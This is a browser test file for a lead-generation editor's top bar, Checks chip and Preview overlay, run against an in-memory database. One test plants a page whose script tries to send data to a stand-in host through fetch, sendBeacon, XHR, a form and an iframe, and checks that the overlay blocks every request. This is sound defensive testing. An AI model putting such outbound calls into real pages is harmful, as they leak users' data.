// P07 WI-01 and WI-14a: the behaviours of the Studio's top bar and its Preview overlay that the design checks
// (tools/p07/checks/WI-01.cjs, WI-14a.cjs) do not hold. The real editor in Chromium over a fresh in-memory database;
// every request of the page is answered here, so nothing leaves this machine.
//   Top bar   the unsaved mark moves nothing; Save is pressed where it stood; a section no funnel uses; ⋯ takes an entry;
//             the Checks chip agrees with the Checks list.
//   Overlay   the keyboard stays inside and goes back; a page that cannot be drawn says so; the theme's name; the drawn
//             page has the device's height and sends nothing.
// The saved event (section and revision beside the body): inspector-engine-studio-hook.test.ts.
import { exactWait } from "./helpers/page-ready";
import { existsSync } from "node:fs";
import { chromium, type Browser, type Page } from "playwright";
import { afterAll, afterEach, beforeAll, describe, expect, it } from "vitest";
import admin from "../src/admin/router";
import { makeKvStub } from "./helpers/leadgen-analytics-harness";
import { createDb, env, hasSqlite, type SqliteDb } from "./helpers/x06-a2-sqlite";

const ORIGIN = "https://studio.test";
type Obj = Record<string, any>;

describe.skipIf(!hasSqlite || !existsSync(chromium.executablePath()))("the Studio's top bar and Preview", () => {
  let db: SqliteDb, browser: Browser, page: Page, used = "", unused = "", blocked = "", harbour = "", failPages = false;
  // The two checks of a section: planted answers, and how many were asked for and given.
  type Side = "save" | "publish";
  type Answer = { status: number; body: unknown; after?: number } | "fails";
  let planted: Partial<Record<Side, Answer>> = {}, checks = { asked: 0, answered: 0 };
  let writes: { method: string; path: string; body: string }[] = [];
  let ask: (path: string, init: RequestInit) => Promise<Response>;

  beforeAll(async () => {
    db = createDb();
    const { kv, store } = makeKvStub();
    kv.list = async ({ prefix } = {}) => ({ keys: [...store.keys()].filter(n => n.startsWith(prefix ?? "")).map(name => ({ name })), list_complete: true, cacheStatus: null });
    const bindings = { ...env(db), CACHE: kv };
    ask = async (path, init) => {
      const later: Promise<unknown>[] = [];
      const res = await admin.request(path, init, bindings, { waitUntil: (p: Promise<unknown>) => { later.push(p); }, passThroughOnException() {}, props: {},
        exports: { PublicPage: { purgeTags: async () => ({ success: true, errors: [] }) } } } as never);
      await Promise.all(later);
      return res;
    };
    const send = async (method: string, path: string, body: unknown): Promise<Obj> => {
      const res = await ask(`/api/admin/leadgen${path}`, { method, headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
      const text = await res.text();
      if (!res.ok) throw new Error(`${method} ${path}: ${res.status} ${text.slice(0, 300)}`);
      return JSON.parse(text) as Obj;
    };
    const section = async (section_name: string, more: Obj[] = []) => String((await send("POST", "/sections", { section_name, activity: "Sample", vertical: "Sample",
      headline_text: "Sample headline", subheadline_text: null, status: "active", continue_mode: "button", content_json: { components: [
        { type: "QuestionHeadline", question_id: "q_title", bind: "section_headline" }, { type: "ContinueButton", question_id: "q_next", props: { label: "Next" } }, ...more] } })).public_id);
    [used, unused] = [await section("Used screen"), await section("Lonely screen")];
    blocked = await section("Blocked screen", [{ type: "TextBlock", question_id: "q_copy", props: { text: "Dear {{nobody}}" } }]);
    const quote = await send("POST", "/quotes", { quote_name: "Harbour quote", funnel_name: "Harbour funnel", activity: "Sample", verticals: ["Sample"], status: "active" });
    harbour = quote.public_id;
    await send("PUT", `/variants/${quote.funnels[0].variants[0].public_id}`, { pages: [{ name: "One", slots: [{ kind: "fixed", section_id: used }] }, { name: "Two", slots: [{ kind: "fixed", section_id: blocked }] }] });
    browser = await chromium.launch();
  }, 120_000);
  afterEach(async () => { failPages = false; planted = {}; await page?.close(); });
  afterAll(async () => { await browser?.close(); db?.close(); });

  const bar = () => page.locator("[data-studio-topbar]");
  const named = (name: RegExp) => bar().getByRole("button", { name }).locator("visible=true").first();
  const open = async (id: string, width: number, first?: () => void) => {
    page = await browser.newPage({ viewport: { width, height: 900 } });
    page.setDefaultTimeout(8_000);
    if (first) await page.addInitScript(first);
    writes = [];
    const mine = checks = { asked: 0, answered: 0 }; // a late answer to the page before counts there
    page.on("dialog", d => { d.accept().catch(() => {}); });
    await page.route("**/*", async route => {
      const req = route.request(), url = new URL(req.url());
      if (url.origin !== ORIGIN || !url.pathname.includes("/admin/leadgen/")) return route.abort();
      if (req.method() !== "GET") writes.push({ method: req.method(), path: url.pathname, body: req.postData() ?? "" });
      if (failPages && req.method() !== "GET" && /\/preview$/.test(url.pathname)) return route.fulfill({ status: 500, contentType: "application/json", body: '{"error":"no"}' });
      const side: Side | undefined = /\/check-save$/.test(url.pathname) ? "save" : /\/dyn\/check\/section\//.test(url.pathname) ? "publish" : undefined;
      const answer = side && planted[side];
      if (side) mine.asked++;
      if (answer) {
        if (answer !== "fails") await new Promise(done => setTimeout(done, answer.after ?? 0));
        await (answer === "fails" ? route.abort() : route.fulfill({ status: answer.status, contentType: "application/json", body: JSON.stringify(answer.body) })).catch(() => {});
        mine.answered++;
        return;
      }
      const res = await ask(url.pathname + url.search, { method: req.method(), headers: req.headers(), body: req.postData() ?? undefined });
      await route.fulfill({ status: res.status, headers: Object.fromEntries(res.headers), body: Buffer.from(await res.arrayBuffer()) });
      if (side) mine.answered++;
    });
    await page.goto(`${ORIGIN}/admin/leadgen/sections/${id}/edit`);
    await bar().getByText(id === unused ? /^used in 0 funnels$/i : /^used in 1 funnel$/i)
      .first().waitFor({ state: "attached", timeout: 5000 });
    // The bar stands still: its chips are filled in after the page has loaded.
    let last = "", same = 0;
    for (let i = 0; i < 80 && same < 5; i++) {
      const now = await bar().evaluate(el => JSON.stringify([...(el as any).querySelectorAll("*")].map((e: any) => { const b = e.getBoundingClientRect(); return [b.x, b.y, b.width]; })));
      same = now === last ? same + 1 : 0;
      last = now;
      await page.waitForTimeout(50);
    }
  };
  const nameField = () => bar().locator('input:not([type="hidden"]),textarea,[contenteditable="true"]').locator("visible=true").first();
  /** The cursor behind the name's last letter. By script: the End key scrolls the page on a Mac. */
  const atTheEnd = () => nameField().evaluate(el => {
    const field = el as any, view = globalThis as any;
    field.focus();
    if (field.setSelectionRange) field.setSelectionRange(field.value.length, field.value.length);
    else view.getSelection().selectAllChildren(field), view.getSelection().collapseToEnd();
  });
  const places = async () => {
    const box = async (l: ReturnType<typeof nameField>) => { const b = await l.boundingBox(); if (!b) throw new Error("not drawn"); return b; };
    return { name: await box(nameField()), status: await box(bar().getByText(/^(active|draft)$/i).first()), usage: await box(page.viewportSize()!.width < 900 ? bar().locator(".builder-context > summary").first() : bar().getByText(/^used in 1 funnel$/i).filter({visible:true}).first()), save: await box(named(/^Save$/)) };
  };
  /** Everything small that is drawn in the bar, to see the unsaved mark come. */
  const drawn = () => bar().evaluate(el => [...(el as any).querySelectorAll("*")].filter((e: any) => { const b = e.getBoundingClientRect(); return e.checkVisibility({ visibilityProperty: true, opacityProperty: true }) && b.width > 0 && b.height > 0; }).length);

  // Two scripts write the chip: one asks what stops a save, the other what stops publishing. The person sees one number and one list.
  // T119: the list has no pills any more. Its lines are counted by their marks, and its status line says which answer is missing.
  describe("the Checks chip and the Checks list say the same", () => {
    const LATE = 1_500;
    const FINE: Answer = { status: 200, body: { ok: true } }, NOTHING: Answer = { status: 200, body: { findings: [] } };
    const found = (message: string, level = "block"): Answer => ({ status: 200, body: { findings: [{ rule: "raw_code", level, message, section: used, qid: "q_next", tab: "content", key: `raw_code.${message}`,
      quote: harbour, quote_name: "Harbour quote" }] } }); // the server names the quote on every finding
    const refused = (message: string): Answer => ({ status: 400, body: { error: "Validation failed", fields: { "content.components[1].props.label": message } } });
    const later = (answer: Answer): Answer => answer === "fails" ? answer : { ...answer, after: LATE };
    const chip = async () => (await bar().locator("[data-studio-validation-chip]").innerText()).trim();
    const LOST = "Checks not loaded. Press Check again.";
    /** The findings in the list, those in a funnel's fold too. */
    const count = (level: string) => page.locator(`[data-check-rows] li[data-level="${level}"]`).count();
    const status = async () => (await page.locator("[data-check-status]").textContent())!.trim();
    /** Both checks have answered, and nobody asks again (the Studio asks 0.4 seconds after an edit). */
    const quiet = async () => {
      for (let still = 0, last = -1, i = 0; still < 8; i++) {
        if (i > 120) throw new Error(`the checks do not come to rest: ${checks.asked} asked, ${checks.answered} answered`);
        still = checks.asked === checks.answered && checks.asked === last ? still + 1 : 0;
        last = checks.asked;
        await page.waitForTimeout(100);
      }
    };
    const edit = async () => { await atTheEnd(); await page.keyboard.type("m"); };
    const now = async () => ({ chip: await chip(), blocked: await count("block"), warnings: await count("warning"), status: await status() });
    const rows = (text: string) => page.locator("[data-check-rows] > *").filter({ hasText: text }).count();
    /** Every text the chip has shown since the page opened. */
    const shown = () => page.evaluate(() => (globalThis as any).p07chip as string[]);
    const start = async (answers: typeof planted) => {
      planted = answers;
      await open(used, 1280, () => { // runs in the page
        const seen: string[] = (globalThis as any).p07chip = [];
        setInterval(() => {
          const text = (globalThis as any).document.querySelector("[data-studio-validation-chip]")?.textContent.trim();
          if (text && seen.at(-1) !== text) seen.push(text);
        }, 10);
      });
      await edit();
      await quiet();
    };

    it.each([["the save check", {}], ["the publish check", { publish: later(found("Nobody knows this word")) }]])("something stops publishing and %s answers last: Checks (1), never ✓", async (_last, late) => {
      await start({ save: FINE, publish: found("Nobody knows this word"), ...late });
      expect(await now()).toEqual({ chip: "Checks (1)", blocked: 1, warnings: 0, status: "" });
      expect(await rows("Nobody knows this word")).toBe(1);
      expect(await shown()).not.toContain("Checks ✓");
    }, 60_000);

    it.each([["the publish check", { publish: later(NOTHING) }], ["the save check", { save: later(refused("This label is too long")) }]])("something stops the save and %s answers last: the list shows it and counts it", async (_last, late) => {
      await start({ save: refused("This label is too long"), publish: NOTHING, ...late });
      expect(await now()).toEqual({ chip: "Checks (1)", blocked: 1, warnings: 0, status: "" });
      expect(await rows("This label is too long")).toBe(1);
      planted = { save: FINE, publish: NOTHING };
      await edit();
      await quiet();
      expect(await now(), "after the fix").toEqual({ chip: "Checks ✓", blocked: 0, warnings: 0, status: "" });
      expect(await rows("This label is too long")).toBe(0);
      expect(await rows("Nothing to fix here.")).toBe(1);
    }, 60_000);

    it("✓ comes only when both have answered", async () => {
      await start({ save: FINE, publish: later(NOTHING) });
      expect(await now()).toEqual({ chip: "Checks ✓", blocked: 0, warnings: 0, status: "" });
      planted = { save: later(FINE), publish: NOTHING };
      await edit();
      await exactWait(page, 700); // asked again, not answered yet
      expect(await now()).toEqual({ chip: "Checks", blocked: 0, warnings: 0, status: "Checking…" });
      expect(await rows("Nothing to fix here.")).toBe(0);
      await quiet();
      expect(await now()).toEqual({ chip: "Checks ✓", blocked: 0, warnings: 0, status: "" });
    }, 60_000);

    it.each(["publish", "save"] as const)("no ✓ when the %s check can't be reached", async side => {
      await start({ save: FINE, publish: NOTHING, [side]: "fails" });
      expect(await now()).toEqual({ chip: "Checks", blocked: 0, warnings: 0, status: LOST });
      expect(await rows("Nothing to fix here."), "nothing is called fine").toBe(0);
      expect(await shown()).not.toContain("Checks ✓");
    }, 60_000);

    it.each([["the same message counts once", "This label is too long", 1], ["two messages count twice", "Nobody knows this word", 2]])("from both checks: %s", async (_name, message, n) => {
      await start({ save: refused("This label is too long"), publish: found(message) });
      expect(await now()).toEqual({ chip: `Checks (${n})`, blocked: n, warnings: 0, status: "" });
      expect(await rows("This label is too long")).toBe(1);
      expect(await rows(message)).toBe(1);
    }, 60_000);

    it("a passed line stands in the list and counts nowhere", async () => {
      await start({ save: FINE, publish: found("Every screen has a way forward", "ok") });
      expect(await now()).toEqual({ chip: "Checks ✓", blocked: 0, warnings: 0, status: "" });
      expect(await rows("Every screen has a way forward")).toBe(1);
    }, 60_000);

    it("a warning stands in the list, isn't counted and takes the ✓ away", async () => {
      await start({ save: FINE, publish: found("This picture is small", "warning") });
      expect(await now()).toEqual({ chip: "Checks", blocked: 0, warnings: 1, status: "" });
      expect(await rows("This picture is small")).toBe(1);
      expect(await shown()).not.toContain("Checks ✓");
    }, 60_000);

    it("the server's own answers: a word nobody knows, on opening, after an edit and after the fix", async () => {
      await open(blocked, 1280);
      await quiet();
      expect(await count("block"), "the list holds the unknown word").toBe(1);
      expect(await chip(), "on opening").toBe("Checks (1)");
      await edit();
      await quiet();
      expect(await chip(), "after an edit").toBe("Checks (1)");
      // The word is mended in the store, and the person asks for the check again.
      db.prepare("UPDATE leadgen_sections SET content_json = replace(content_json, ' {{nobody}}', '') WHERE public_id = ?").run(blocked);
      await bar().locator("[data-studio-validation-chip]").click();
      await page.getByRole("button", { name: "Check again" }).click();
      await quiet();
      expect(await count("block"), "after the fix").toBe(0);
      expect(await status(), "after the fix").toBe("");
      expect(await chip(), "after the fix").toBe(await count("warning") ? "Checks" : "Checks ✓");
    }, 60_000);
  });

  describe.each([1280, 375])("top bar at %i", width => {
    it("one typed letter moves nothing but by the name's own growth", async () => {
      await open(used, width);
      await atTheEnd();
      const before = await places(), marks = await drawn();
      await page.keyboard.type("m");
      await expect.poll(drawn, { message: "the unsaved mark appears" }).toBeGreaterThan(marks);
      const after = await places(), grown = Math.max(0, after.name.width - before.name.width);
      expect(Math.abs(after.name.x - before.name.x), "the name").toBeLessThanOrEqual(1);
      for (const chip of ["status", "usage"] as const) {
        const moved = after[chip].x - before[chip].x;
        expect(moved, `${chip} moved ${moved} px, the name grew ${grown} px`).toBeGreaterThanOrEqual(-1);
        expect(moved, `${chip} moved ${moved} px, the name grew ${grown} px`).toBeLessThanOrEqual(grown + 1);
      }
      expect(Math.abs(after.save.x - before.save.x), "Save").toBeLessThanOrEqual(1);
      for (const key of ["name", "status", "usage", "save"] as const) expect(Math.abs(after[key].y - before[key].y), `${key} up or down`).toBeLessThanOrEqual(1);
    }, 60_000);

    it("Save is pressed at the place it had before the letter", async () => {
      await open(used, width);
      const stored = () => (db.prepare("SELECT section_name AS name FROM leadgen_sections WHERE public_id = ?").get(used) as Obj).name as string;
      const was = stored(), { save } = await places();
      await atTheEnd();
      await page.keyboard.type("m");
      await page.mouse.click(save.x + save.width / 2, save.y + save.height / 2);
      await expect.poll(stored, { timeout: 8_000 }).toBe(`${was}m`);
      expect(writes.filter(w => w.method === "PATCH")).toHaveLength(1);
    }, 60_000);

    it("a section no funnel uses says so, on the chip and in its list", async () => {
      await open(unused, width);
      if (width < 900) await bar().locator(".builder-context > summary").first().click();
      const chip = bar().getByText(/^used in 0 funnels$/i).filter({ visible: true }).first();
      const label = await chip.innerText();
      await chip.click();
      const list = page.locator("[data-studio-usage-list]");
      await list.getByText(/not used in a funnel yet/i).first().waitFor();
      expect(await list.innerText()).not.toMatch(/\bquotes?\b/i);
      expect(label + " " + await list.innerText()).not.toContain("Harbour");
      expect(await list.getByText(/^No locks$/i).filter({ visible: true }).count(), await list.innerText()).toBe(1);
    }, 60_000);

    it("⋯ takes an entry from another part of the Studio, and pressing it opens that part once", async () => {
      await open(used, width);
      await page.evaluate(() => {
        const w = globalThis as any;
        w.p07opened = 0;
        w.__studio.more.add({ id: "p07-try", label: "Try this", open: () => { w.p07opened++; } });
      });
      const entry = page.getByRole("button", { name: "Try this", exact: true });
      expect(await entry.isVisible(), "not before ⋯ is pressed").toBe(false);
      await bar().getByText("⋯", { exact: true }).locator("visible=true").first().click();
      await entry.click();
      expect(await page.evaluate(() => (globalThis as any).p07opened)).toBe(1);
    }, 60_000);
  });

  const overlay = () => page.getByRole("dialog", { name: "Preview" });
  const focusIsInside = () => overlay().evaluate(el => (el as any).contains((globalThis as any).document.activeElement));
  const focused = () => page.evaluate(() => { const e = (globalThis as any).document.activeElement; return (e?.innerText || e?.getAttribute("aria-label") || e?.tagName || "nothing").trim().slice(0, 60) as string; });

  it("Preview by keyboard: focus goes in, Tab stays in both ways, and × and Esc bring it back to ▶ Preview", async () => {
    await open(used, 1280);
    const show = named(/Preview$/), out: string[] = [];
    for (const how of ["Escape", "×"]) {
      await show.focus();
      await page.keyboard.press("Enter");
      await overlay().waitFor();
      expect(await focusIsInside(), "on opening").toBe(true);
      await overlay().locator("iframe").nth(1).waitFor();
      for (const key of ["Tab", "Shift+Tab"]) for (let i = 1; i <= 12; i++) {
        await page.keyboard.press(key);
        if (!(await focusIsInside())) { out.push(`${key} ${i} went to "${await focused()}"`); break; }
      }
      if (how === "Escape") await page.keyboard.press("Escape");
      else { await overlay().getByRole("button", { name: /^(×|Close)$/ }).focus(); await page.keyboard.press("Enter"); }
      await overlay().waitFor({ state: "hidden" });
      expect(await show.evaluate(el => el === (globalThis as any).document.activeElement), `after ${how} the focus is on "${await focused()}"`).toBe(true);
    }
    expect(out).toEqual([]);
  }, 90_000);

  it("a page that cannot be drawn leaves a note, not an empty frame", async () => {
    await open(used, 1280);
    failPages = true;
    await named(/Preview$/).click();
    await overlay().getByText(/could not|couldn't|can't|cannot/i).locator("visible=true").first().waitFor();
    expect(await overlay().locator("iframe").locator("visible=true").count()).toBe(0);
  }, 60_000);

  // ---- the two functions behind the overlay ------------------------------------------------------------------------------
  const MODULE = "../src/admin/leadgen/studio/preview-overlay";
  const functions = async () => await import(/* @vite-ignore */ MODULE) as {
    quoteThemeName(funnel: Obj | undefined, version: Obj | undefined, themes: { id: string; name: string }[]): string;
    overlayDocument(html: string, height: number): string;
  };

  it("a quote's theme in the list: its version's, else its funnel's, else its own colours, else Navy (default)", async () => {
    const { quoteThemeName } = await functions();
    const themes = [{ id: "a", name: "Lantern" }, { id: "b", name: "Harbour" }];
    const funnel = { theme_json: { theme_id: "a", version: 2 } }, version = { frame_overrides_json: { theme_id: "b" } };
    expect(quoteThemeName(funnel, version, themes)).toBe("Harbour");
    expect(quoteThemeName(funnel, { frame_overrides_json: {} }, themes)).toBe("Lantern");
    expect(quoteThemeName({ theme_json: { roles: { accent: "#123456" } } }, undefined, themes)).toBe("own theme");
    for (const nothing of [undefined, {}, { theme_json: null }, { theme_json: {} }, { theme_json: { version: 2 } }]) expect(quoteThemeName(nothing, undefined, themes)).toBe("Navy (default)");
  });

  it("the drawn page has the device's height in every unit, wherever its own frame grows to", async () => {
    const { overlayDocument } = await functions();
    const units = ["vh", "svh", "lvh", "dvh"];
    const html = `<!doctype html><html><head><style>${units.map(u => `#${u}{height:50${u}}`).join("")}#half{height:12.5vh}</style></head><body>`
      + `${units.map(u => `<div id="${u}"></div><div id="in-${u}" style="height:100${u}"></div>`).join("")}<div id="half"></div><p>Costs 100vh</p></body></html>`;
    page = await browser.newPage({ viewport: { width: 390, height: 3000 } }); // the frame has grown past the phone
    await page.setContent(overlayDocument(html, 844));
    const heights = await page.evaluate(() => Object.fromEntries([...(globalThis as any).document.querySelectorAll("div[id]")].map((e: any) => [e.id, e.getBoundingClientRect().height])));
    expect(heights).toEqual({ ...Object.fromEntries(units.flatMap(u => [[u, 422], [`in-${u}`, 844]])), half: 105.5 });
    expect(await page.locator("p").innerText(), "words are not touched").toBe("Costs 100vh");
  }, 30_000);

  it("the drawn page sends nothing: no request, no beacon, no form, no page inside it", async () => {
    const { overlayDocument } = await functions();
    const html = `<!doctype html><html><head></head><body><form id="f" action="https://leak.test/form" method="post"><input name="a" value="1"></form>
      <iframe src="https://leak.test/frame"></iframe><script>
      fetch("https://leak.test/fetch",{mode:"no-cors"}).catch(function(){});
      try{navigator.sendBeacon("https://leak.test/beacon","x")}catch(e){}
      try{var x=new XMLHttpRequest();x.open("POST","https://leak.test/xhr");x.send("1")}catch(e){}
      setTimeout(function(){document.getElementById("f").submit()},200);</script></body></html>`;
    const sent = async (doc: string) => {
      page = await browser.newPage();
      const seen = new Set<string>();
      await page.route("**/*", route => {
        const url = new URL(route.request().url());
        if (url.origin === ORIGIN) return route.fulfill({ contentType: "text/html", body: "<!doctype html><body></body>" });
        seen.add(url.pathname);
        return route.abort();
      });
      await page.goto(ORIGIN);
      // As the overlay holds it: scripts only, forms allowed here so that the page's own policy must stop them.
      await page.evaluate(srcdoc => { const w = globalThis as any, f = w.document.createElement("iframe"); f.setAttribute("sandbox", "allow-scripts allow-forms"); f.srcdoc = srcdoc; w.document.body.append(f); }, doc);
      await page.waitForTimeout(1_000);
      await page.close();
      return [...seen].sort();
    };
    expect(await sent(html), "without the policy it does send").toEqual(expect.arrayContaining(["/beacon", "/fetch", "/form", "/frame", "/xhr"]));
    expect(await sent(overlayDocument(html, 844))).toEqual([]);
  }, 30_000);
});
